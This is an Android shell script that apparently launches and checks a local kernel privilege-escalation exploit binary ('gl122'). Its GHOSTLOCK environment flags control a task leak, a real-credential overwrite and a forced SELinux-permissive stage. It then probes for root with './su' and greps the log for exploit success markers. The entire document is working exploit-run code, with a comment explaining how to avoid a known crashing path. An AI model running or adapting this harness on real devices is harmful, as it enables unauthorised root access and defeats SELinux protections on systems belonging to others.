#!/system/bin/sh
cd /data/local/tmp || exit 1
L=/data/local/tmp/exp4_$$.log
rm -f "$L"
# FORCE_W1: without it a boot that is already permissive makes W1 short-circuit
# ("SELinux already permissive") and the run goes straight to W2-alone, which
# is the known-crashing path.  Forcing it makes the script valid on any boot.
(GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 GHOSTLOCK_W2_SECOND=realcred \
 GHOSTLOCK_FORCE_W1=1 GHOSTLOCK_FLUSH=1 GHOSTLOCK_CHILD_EXIT_SECS=50 ${GL_ENV:-} \
 nohup ./gl122 >>"$L" 2>&1 </dev/null &)
sleep 58
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
echo "rootprobe=[$(./su -c 'echo ROOT-OK' </dev/null 2>/dev/null | tail -1)]"
grep -aE 'route won|prepare_kernel_page ok|doors open|hook' "$L" 2>/dev/null | tail -6
